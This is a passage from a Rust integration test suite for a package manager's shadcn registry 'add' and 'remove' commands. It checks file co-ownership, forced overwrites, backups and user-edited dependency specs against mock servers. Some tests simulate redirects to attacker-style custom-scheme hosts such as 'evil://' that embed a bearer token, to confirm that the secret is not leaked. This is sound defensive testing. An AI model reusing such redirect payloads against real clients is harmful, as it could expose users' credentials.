        drop_a_graph.store(0, Ordering::SeqCst);
        b_case_ver.store(1, Ordering::SeqCst);
        let p5 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p5,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        lpm(&p5)
            .args([
                "add",
                "@t/graph-a",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p5)
            .args([
                "add",
                "@t/graph-b",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        std::fs::rename(
            p5.path().join("src/components/ui/button.tsx"),
            p5.path().join("src/components/ui/Button.tsx"),
        )
        .unwrap();
        b_case_ver.store(2, Ordering::SeqCst);
        lpm(&p5)
            .args([
                "add",
                "@t/graph-b",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p5).args(["remove", "@t/graph-b"]).assert().success();
        assert!(
            p5.file_exists("src/components/ui/Button.tsx"),
            "removing @t/graph-b after local rename must preserve file for @t/graph-a"
        );
        lpm(&p5).args(["remove", "@t/graph-a"]).assert().success();
        assert!(!p5.file_exists("src/components/ui/Button.tsx"));
    }

    // 5. `--dry-run --json` must report `"overwrite"` for same-origin version drift.
    let p6 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p6,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&p6)
        .args([
            "add",
            "@t/drift-btn",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    drift_ver.store(2, Ordering::SeqCst);
    let drift_url = format!("{}/r/drift-btn.json", shadcn_server.uri());
    let dry_out = lpm(&p6)
        .args([
            "add",
            &drift_url,
            "--dry-run",
            "--yes",
            "--no-install-deps",
            "--no-skills",
            "--json",
        ])
        .output()
        .expect("run dry-run");
    assert!(dry_out.status.success());
    let dry_json: serde_json::Value = serde_json::from_slice(&dry_out.stdout).unwrap();
    assert_eq!(
        dry_json["files"][0]["action"],
        json!("overwrite"),
        "dry-run must match real run overwrite for same-origin version drift: {dry_json}"
    );
}

#[tokio::test]
async fn shadcn_direct_url_beats_transitive_namespace_and_extensionless_utils_and_parent_paths_behave()
 {
    let shadcn_server = MockServer::start().await;

    Mock::given(method("GET"))
        .and(path("/r/direct-a.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "direct-a",
            "type": "registry:ui",
            "files": [{
                "path": "ui/direct-a.tsx",
                "type": "registry:ui",
                "content": "export const DirectA = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/parent-ns.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "parent-ns",
            "type": "registry:ui",
            "registryDependencies": ["@t/direct-a"],
            "files": [{
                "path": "ui/parent-ns.tsx",
                "type": "registry:ui",
                "content": "export const ParentNs = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/utils-mts.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "utils-mts",
            "type": "registry:block",
            "files": [
                { "path": "lib/utils.ts", "type": "registry:lib", "content": "export const TsU = 1;\n" },
                { "path": "lib/utils.mts", "type": "registry:lib", "content": "export const MtsU = 1;\n" },
                {
                    "path": "components/caller.tsx",
                    "type": "registry:component",
                    "content": "import { TsU } from \"@/lib/utils.js\";\nimport { MtsU } from \"@/lib/utils.mjs\";\nimport { Btn } from \"@/components/ui\";\nexport const C = [TsU, MtsU, Btn];\n"
                }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/scheme-redir.json"))
        .respond_with(
            ResponseTemplate::new(302)
                .insert_header("location", "topsecrettoken999://h.example/x.json"),
        )
        .mount(&shadcn_server)
        .await;

    // 1. Direct `/r/direct-a.json?name=direct-a` alongside parent requiring
    //    transitive `@t/direct-a` must remain removable by the direct URL.
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    let direct_url = format!("{}/r/direct-a.json?name=direct-a", shadcn_server.uri());
    lpm(&p1)
        .args([
            "add",
            "@t/parent-ns",
            &direct_url,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p1).args(["remove", "@t/parent-ns"]).assert().success();
    assert!(p1.file_exists("src/components/ui/direct-a.tsx"));
    lpm(&p1).args(["remove", &direct_url]).assert().success();
    assert!(
        !p1.file_exists("src/components/ui/direct-a.tsx"),
        "removing explicitly requested direct URL must remove direct-a.tsx"
    );

    // 2. Extensionless exact `@utils -> ./src/lib/utils` must NOT collapse
    //    `lib/utils.mts` into `@utils`, and `"@acme/ui/*": ["../packages/ui/*"]`
    //    under `"@acme/*": ["./packages/*"]` must emit `"@acme/ui/index"`.
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    p2.write_file(
        "tsconfig.json",
        r#"{ "compilerOptions": { "paths": { "~/*": ["./src/*"], "@utils": ["./src/lib/utils"], "@acme/*": ["./packages/*"], "@acme/ui/*": ["../packages/ui/*"] } } }"#,
    );
    p2.write_file(
        "components.json",
        &serde_json::to_string_pretty(&json!({
            "style": "new-york",
            "aliases": {
                "components": "~/components",
                "ui": "@acme/ui",
                "utils": "@utils",
                "lib": "~/lib",
                "hooks": "~/hooks"
            },
            "registries": { "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }
        }))
        .unwrap(),
    );
    lpm(&p2)
        .args([
            "add",
            "@t/utils-mts",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let caller = p2.read_file("src/components/caller.tsx");
    assert!(
        caller.contains(r#"TsU } from "@utils""#),
        "lib/utils.ts should map to @utils: {caller}"
    );
    assert!(
        caller.contains(r#"MtsU } from "~/lib/utils.mjs""#),
        "extensionless exact @utils must not capture lib/utils.mts: {caller}"
    );
    assert!(
        caller.contains(r#"Btn } from "@acme/ui/index""#),
        "parent-escaping ../packages/ui/* must not be treated as bare-importable via ./packages/*: {caller}"
    );

    // 3. Redirect echoing lowercased secret in custom scheme must be rejected
    //    without leaking the secret.
    let p3 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p3,
        json!({
            "@priv": {
                "url": format!("{}/r/{{name}}.json", shadcn_server.uri()),
                "headers": { "Authorization": "Bearer ${SCHEME_TOK}" }
            }
        }),
    );
    let host_port = shadcn_server
        .uri()
        .strip_prefix("http://")
        .unwrap()
        .to_string();
    let out = lpm(&p3)
        .env("SCHEME_TOK", "TopSecretToken999")
        .args([
            "add",
            "@priv/scheme-redir",
            "--allow-registry-env",
            &format!("{host_port}:SCHEME_TOK"),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .expect("run scheme redirect test");
    assert!(!out.status.success());
    let combined = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        !combined.to_ascii_lowercase().contains("topsecrettoken999"),
        "redirect scheme secret leaked in output: {combined}"
    );
}

#[tokio::test]
async fn shadcn_user_file_converging_back_to_original_bytes_and_multi_force_layers_restore_cleanly()
{
    use std::sync::Arc;
    use std::sync::atomic::{AtomicUsize, Ordering};

    let shadcn_server = MockServer::start().await;
    let a_mode = Arc::new(AtomicUsize::new(1));
    let a_mode_clone = Arc::clone(&a_mode);
    let b_drop = Arc::new(AtomicUsize::new(0));
    let b_drop_clone = Arc::clone(&b_drop);

    Mock::given(method("GET"))
        .and(path("/r/conv-a.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let content = match a_mode_clone.load(Ordering::SeqCst) {
                1 => "export const Val = 'X';\n",
                2 => "// USER ORIG CONV\n",
                _ => "export const Val = 'E';\n",
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "conv-a",
                "type": "registry:ui",
                "files": [{
                    "path": "ui/button.tsx",
                    "type": "registry:ui",
                    "content": content
                }]
            }))
        })
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/conv-b.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let files = if b_drop_clone.load(Ordering::SeqCst) > 0 {
                json!([{
                    "path": "ui/b-only.tsx",
                    "type": "registry:ui",
                    "content": "export const BOnly = 1;\n"
                }])
            } else {
                json!([{
                    "path": "ui/button.tsx",
                    "type": "registry:ui",
                    "content": "export const Val = 'X';\n"
                }])
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "conv-b",
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;

    for name in ["same-u-1", "same-u-2", "same-u-3"] {
        Mock::given(method("GET"))
            .and(path(format!("/r/{name}.json")))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": name,
                "type": "registry:ui",
                "files": [{
                    "path": "ui/button.tsx",
                    "type": "registry:ui",
                    "content": "// USER ORIG CONV\n"
                }]
            })))
            .mount(&shadcn_server)
            .await;
    }

    // 1. Pre-existing user file `U`, `A --force (X)`, `B (co-owns X)`, then
    //    `A` updates back to `U`. BOTH removal orders MUST preserve `U`!
    for remove_order in [["@t/conv-a", "@t/conv-b"], ["@t/conv-b", "@t/conv-a"]] {
        a_mode.store(1, Ordering::SeqCst);
        b_drop.store(0, Ordering::SeqCst);
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file("src/components/ui/button.tsx", "// USER ORIG CONV\n");
        lpm(&p)
            .args([
                "add",
                "@t/conv-a",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p)
            .args([
                "add",
                "@t/conv-b",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        // `A` updates back to the exact bytes of `USER ORIG CONV`.
        a_mode.store(2, Ordering::SeqCst);
        lpm(&p)
            .args([
                "add",
                "@t/conv-a",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p).args(["remove", remove_order[0]]).assert().success();
        lpm(&p).args(["remove", remove_order[1]]).assert().success();
        assert_eq!(
            p.read_file("src/components/ui/button.tsx"),
            "// USER ORIG CONV\n",
            "order {remove_order:?} must preserve user original file when A converged back to U"
        );
        assert!(!p.file_exists("lpm-sources.json"));
    }

    // 2. Three `--force` installs with identical bytes over an identical user
    //    file must unwind cleanly in any order without "ambiguous overwrite chain".
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p2.write_file("src/components/ui/button.tsx", "// USER ORIG CONV\n");
    for pkg in ["@t/same-u-1", "@t/same-u-2", "@t/same-u-3"] {
        lpm(&p2)
            .args([
                "add",
                pkg,
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
    }
    for pkg in ["@t/same-u-1", "@t/same-u-2", "@t/same-u-3"] {
        lpm(&p2).args(["remove", pkg]).assert().success();
    }
    assert_eq!(
        p2.read_file("src/components/ui/button.tsx"),
        "// USER ORIG CONV\n"
    );
    assert!(!p2.file_exists("lpm-sources.json"));

    // 3. `A(Create, X)` -> `B --force (X)` -> `A` updates to `E` -> removing
    //    both cleanly deletes `button.tsx` with empty state.
    a_mode.store(1, Ordering::SeqCst);
    b_drop.store(0, Ordering::SeqCst);
    let p3 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p3,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&p3)
        .args([
            "add",
            "@t/conv-a",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p3)
        .args([
            "add",
            "@t/conv-b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    a_mode.store(3, Ordering::SeqCst);
    lpm(&p3)
        .args([
            "add",
            "@t/conv-a",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p3).args(["remove", "@t/conv-b"]).assert().success();
    lpm(&p3).args(["remove", "@t/conv-a"]).assert().success();
    assert!(!p3.file_exists("src/components/ui/button.tsx"));
    assert!(!p3.file_exists("lpm-sources.json"));

    // 4. `A(Create, X)` -> `B --force (X)` -> `B` drops file in batch update
    //    `add A B` -> removing both deletes `button.tsx` cleanly.
    a_mode.store(1, Ordering::SeqCst);
    b_drop.store(0, Ordering::SeqCst);
    let p4 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p4,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&p4)
        .args([
            "add",
            "@t/conv-a",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p4)
        .args([
            "add",
            "@t/conv-b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    b_drop.store(1, Ordering::SeqCst);
    lpm(&p4)
        .args([
            "add",
            "@t/conv-a",
            "@t/conv-b",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p4).args(["remove", "@t/conv-b"]).assert().success();
    lpm(&p4).args(["remove", "@t/conv-a"]).assert().success();
    assert!(!p4.file_exists("src/components/ui/button.tsx"));
    assert!(!p4.file_exists("lpm-sources.json"));
}

#[tokio::test]
async fn shadcn_in_graph_and_orphan_handoffs_respect_external_peers_order_edited_deps_and_elsewhere_backups()
 {
    use std::sync::Arc;
    use std::sync::atomic::{AtomicUsize, Ordering};

    let npm_mock = MockRegistry::start().await;
    let dep_tarball_10 = crate::support::mock_registry::make_tarball("edit-helper", "1.0.0");
    npm_mock
        .with_package("edit-helper", "1.0.0", &dep_tarball_10)
        .await;

    let shadcn_server = MockServer::start().await;
    let drop_a = Arc::new(AtomicUsize::new(0));
    let drop_a_clone = Arc::clone(&drop_a);
    let drop_b = Arc::new(AtomicUsize::new(0));
    let drop_b_clone = Arc::clone(&drop_b);
    let dep_ver_spec = Arc::new(AtomicUsize::new(1));
    let dep_ver_spec_clone = Arc::clone(&dep_ver_spec);

    Mock::given(method("GET"))
        .and(path("/r/layer-a.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let files = if drop_a_clone.load(Ordering::SeqCst) > 0 {
                json!([{ "path": "ui/la.tsx", "type": "registry:ui", "content": "export const LA = 2;\n" }])
            } else {
                json!([
                    { "path": "ui/la.tsx", "type": "registry:ui", "content": "export const LA = 1;\n" },
                    { "path": "ui/shared.tsx", "type": "registry:ui", "content": "export const S = 'X';\n" }
                ])
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "layer-a",
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/layer-b.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let files = if drop_b_clone.load(Ordering::SeqCst) > 0 {
                json!([{ "path": "ui/lb.tsx", "type": "registry:ui", "content": "export const LB = 2;\n" }])
            } else {
                json!([
                    { "path": "ui/lb.tsx", "type": "registry:ui", "content": "export const LB = 1;\n" },
                    { "path": "ui/shared.tsx", "type": "registry:ui", "content": "export const S = 'Y';\n" }
                ])
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "layer-b",
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/layer-c.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "layer-c",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "export const S = 'Z';\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/ext-peer.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "ext-peer",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "export const S = 'X';\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/dep-edit.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let spec = if dep_ver_spec_clone.load(Ordering::SeqCst) == 1 {
                "edit-helper@^1.0.0"
            } else {
                "edit-helper@>=1.0.0"
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "dep-edit",
                "type": "registry:ui",
                "dependencies": [spec],
                "files": [{ "path": "ui/dep-edit.tsx", "type": "registry:ui", "content": "export const DE = 1;\n" }]
            }))
        })
        .mount(&shadcn_server)
        .await;

    let dep_edit_url = format!("{}/r/dep-edit.json", shadcn_server.uri());
    Mock::given(method("GET"))
        .and(path("/r/par-edit.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "par-edit",
            "type": "registry:ui",
            "registryDependencies": [dep_edit_url],
            "files": [{ "path": "ui/par-edit.tsx", "type": "registry:ui", "content": "export const PE = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    for (name, loc) in [
        ("opaque-redir", "TopSecretToken999:pwned"),
        ("nonspecial-redir", "evil://MySecretToken999.example/x.json"),
    ] {
        Mock::given(method("GET"))
            .and(path(format!("/r/{name}.json")))
            .respond_with(ResponseTemplate::new(302).insert_header("location", loc))
            .mount(&shadcn_server)
            .await;
    }

    // 1. Out-of-graph peer `ext-peer` (`Create, X`) + in-graph `layer-a`
    //    (`Create, X`) + in-graph `layer-b` (`Overwrite, Y, bak=X`): updating
    //    `layer-a` (drops) + `layer-b` (keeps) must NOT downgrade `layer-b`!
    drop_a.store(0, Ordering::SeqCst);
    drop_b.store(0, Ordering::SeqCst);
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&p1)
        .args([
            "add",
            "@t/ext-peer",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p1)
        .args([
            "add",
            "@t/layer-a",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p1)
        .args([
            "add",
            "@t/layer-b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    drop_a.store(1, Ordering::SeqCst);
    lpm(&p1)
        .args([
            "add",
            "@t/layer-a",
            "@t/layer-b",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p1).args(["remove", "@t/layer-b"]).assert().success();
    assert_eq!(
        p1.read_file("src/components/ui/shared.tsx"),
        "export const S = 'X';\n",
        "removing layer-b must still restore X for surviving out-of-graph ext-peer"
    );
    lpm(&p1).args(["remove", "@t/ext-peer"]).assert().success();
    assert!(!p1.file_exists("src/components/ui/shared.tsx"));

    // 2. Multi-layer in-graph drops `A(Create, X) -> B(Overwrite, Y, bak=X) ->
    //    C(Overwrite, Z, bak=Y)` with `A` & `B` dropping in `A B C` order
    //    must downgrade `C` cleanly so removing all deletes `shared.tsx`.
    drop_a.store(0, Ordering::SeqCst);
    drop_b.store(0, Ordering::SeqCst);
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&p2)
        .args([
            "add",
            "@t/layer-a",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p2)
        .args([
            "add",
            "@t/layer-b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p2)
        .args([
            "add",
            "@t/layer-c",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    drop_a.store(1, Ordering::SeqCst);
    drop_b.store(1, Ordering::SeqCst);
    lpm(&p2)
        .args([
            "add",
            "@t/layer-a",
            "@t/layer-b",
            "@t/layer-c",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p2).args(["remove", "@t/layer-a"]).assert().success();
    lpm(&p2).args(["remove", "@t/layer-b"]).assert().success();
    lpm(&p2).args(["remove", "@t/layer-c"]).assert().success();
    assert!(
        !p2.file_exists("src/components/ui/shared.tsx"),
        "removing all after A B C drop must delete shared.tsx cleanly"
    );

    // 3. Orphan cleanup must NOT reclaim a user-edited npm dependency spec.
    dep_ver_spec.store(1, Ordering::SeqCst);
    let p3 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p3,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm_with_registry(&p3, &npm_mock.url())
        .args(["add", "@t/par-edit", "--yes", "--no-skills"])
        .assert()
        .success();
    // User manually edits package.json to >=1.0.0, and upstream moves to >=1.0.0.
    let mut pkg_val: serde_json::Value =
        serde_json::from_str(&p3.read_file("package.json")).unwrap();
    pkg_val["dependencies"]["edit-helper"] = json!(">=1.0.0");
    p3.write_file(
        "package.json",
        &serde_json::to_string_pretty(&pkg_val).unwrap(),
    );
    dep_ver_spec.store(2, Ordering::SeqCst);
    lpm_with_registry(&p3, &npm_mock.url())
        .args(["add", "@t/par-edit", "@t/dep-edit", "--yes", "--no-skills"])
        .assert()
        .success();
    lpm(&p3).args(["remove", "@t/par-edit"]).assert().success();
    lpm(&p3).args(["remove", "@t/dep-edit"]).assert().success();
    let pkg_after: serde_json::Value = serde_json::from_str(&p3.read_file("package.json")).unwrap();
    assert_eq!(
        pkg_after["dependencies"]["edit-helper"],
        json!(">=1.0.0"),
        "orphan cleanup must not reclaim user-edited dependency spec: {pkg_after}"
    );

    // 4. Teammate checkout without local `.lpm/added-source-backups/` updating
    //    parent to re-key transitive Overwrite orphan must succeed cleanly.
    dep_ver_spec.store(1, Ordering::SeqCst);
    let p4 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p4,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p4.write_file("src/components/ui/dep-edit.tsx", "// USER ORIGINAL 4\n");
    lpm(&p4)
        .args([
            "add",
            "@t/par-edit",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    // Simulate another machine checkout by deleting local `.lpm/added-source-backups/`.
    let _ = std::fs::remove_dir_all(p4.path().join(".lpm/added-source-backups"));
    lpm(&p4)
        .args([
            "add",
            "@t/par-edit",
            "@t/dep-edit",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();

    // 5. Opaque custom-scheme and non-special mixed-case host redirects must
    //    be rejected without leaking the secret.
    let p5 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p5,
        json!({
            "@priv": {
                "url": format!("{}/r/{{name}}.json", shadcn_server.uri()),
                "headers": { "Authorization": "Bearer ${REDIR_TOK}" }
            }
        }),
    );
    let host_port = shadcn_server
        .uri()
        .strip_prefix("http://")
        .unwrap()
        .to_string();
    for (item, secret, needle) in [
        (
            "@priv/opaque-redir",
            "TopSecretToken999",
            "topsecrettoken999",
        ),
        (
            "@priv/nonspecial-redir",
            "MYSECRETTOKEN999",
            "mysecrettoken999",
        ),
    ] {
        let out = lpm(&p5)
            .env("REDIR_TOK", secret)
            .args([
                "add",
                item,
                "--allow-registry-env",
                &format!("{host_port}:REDIR_TOK"),
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .expect("run redirect probe");
        assert!(!out.status.success(), "{item} must fail");
        let combined = format!(
            "{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        assert!(
            !combined.to_ascii_lowercase().contains(needle),
            "{item} leaked secret in output: {combined}"
        );
    }
}

#[tokio::test]
async fn batch_drop_of_co_owned_user_overwrite_preserves_original_file() {
    let shadcn_server = MockServer::start().await;
    let state = std::sync::Arc::new(std::sync::Mutex::new(1u8));
    let state_a = state.clone();
    Mock::given(method("GET"))
        .and(path("/r/a.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let phase = *state_a.lock().unwrap();
            let files = if phase == 1 {
                json!([{ "path": "ui/button.tsx", "type": "registry:ui", "content": "// user-original\n" }])
            } else {
                json!([{ "path": "ui/a-only.tsx", "type": "registry:ui", "content": "export const A = 1;\n" }])
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "a",
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;
    let state_b = state.clone();
    Mock::given(method("GET"))
        .and(path("/r/b.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let phase = *state_b.lock().unwrap();
            let files = if phase == 1 {
                json!([{ "path": "ui/button.tsx", "type": "registry:ui", "content": "// user-original\n" }])
            } else {
                json!([{ "path": "ui/b-only.tsx", "type": "registry:ui", "content": "export const B = 1;\n" }])
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "b",
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    project.write_file("src/components/ui/button.tsx", "// user-original\n");

    lpm(&project)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args(["add", "@t/b", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();

    *state.lock().unwrap() = 2;

    // Dry-run must not report "remove" on the user's original file.
    let dry = lpm(&project)
        .args([
            "add",
            "@t/a",
            "@t/b",
            "--dry-run",
            "--json",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .expect("dry-run batch drop");
    assert!(dry.status.success());
    let dry_str = String::from_utf8_lossy(&dry.stdout);
    assert!(
        !dry_str.contains("\"action\": \"remove\"") && !dry_str.contains("\"action\":\"remove\""),
        "dry-run must not plan removing user original: {dry_str}"
    );

    lpm(&project)
        .args([
            "add",
            "@t/a",
            "@t/b",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();

    assert!(
        project.file_exists("src/components/ui/button.tsx"),
        "user original button.tsx must survive batch drop"
    );
    assert_eq!(
        project.read_file("src/components/ui/button.tsx"),
        "// user-original\n"
    );
}

#[tokio::test]
async fn batch_drop_of_stacked_create_and_overwrite_removes_file_in_either_arg_order() {
    let shadcn_server = MockServer::start().await;
    let phase = std::sync::Arc::new(std::sync::Mutex::new(1u8));
    let p_a = phase.clone();
    Mock::given(method("GET"))
        .and(path("/r/a.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let files = if *p_a.lock().unwrap() == 1 {
                json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }])
            } else {
                json!([{ "path": "ui/a-new.tsx", "type": "registry:ui", "content": "// A\n" }])
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "a",
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;
    let p_b = phase.clone();
    Mock::given(method("GET"))
        .and(path("/r/b.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let files = if *p_b.lock().unwrap() == 1 {
                json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Y\n" }])
            } else {
                json!([{ "path": "ui/b-new.tsx", "type": "registry:ui", "content": "// B\n" }])
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "b",
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;

    for args in [["@t/a", "@t/b"], ["@t/b", "@t/a"]] {
        *phase.lock().unwrap() = 1;
        let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &project,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        lpm(&project)
            .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
            .assert()
            .success();
        lpm(&project)
            .args([
                "add",
                "@t/b",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();

        *phase.lock().unwrap() = 2;
        lpm(&project)
            .args([
                "add",
                args[0],
                args[1],
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();

        assert!(
            !project.file_exists("src/components/ui/shared.tsx"),
            "shared.tsx must be deleted for order {args:?}"
        );
    }
}

#[tokio::test]
async fn pre_pass2_handoff_preserves_promoted_user_backup_when_create_co_owner_also_drops() {
    let shadcn_server = MockServer::start().await;
    let phase = std::sync::Arc::new(std::sync::Mutex::new(1u8));
    let p_x = phase.clone();
    Mock::given(method("GET"))
        .and(path("/r/x.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let files = if *p_x.lock().unwrap() == 1 {
                json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// D1\n" }])
            } else {
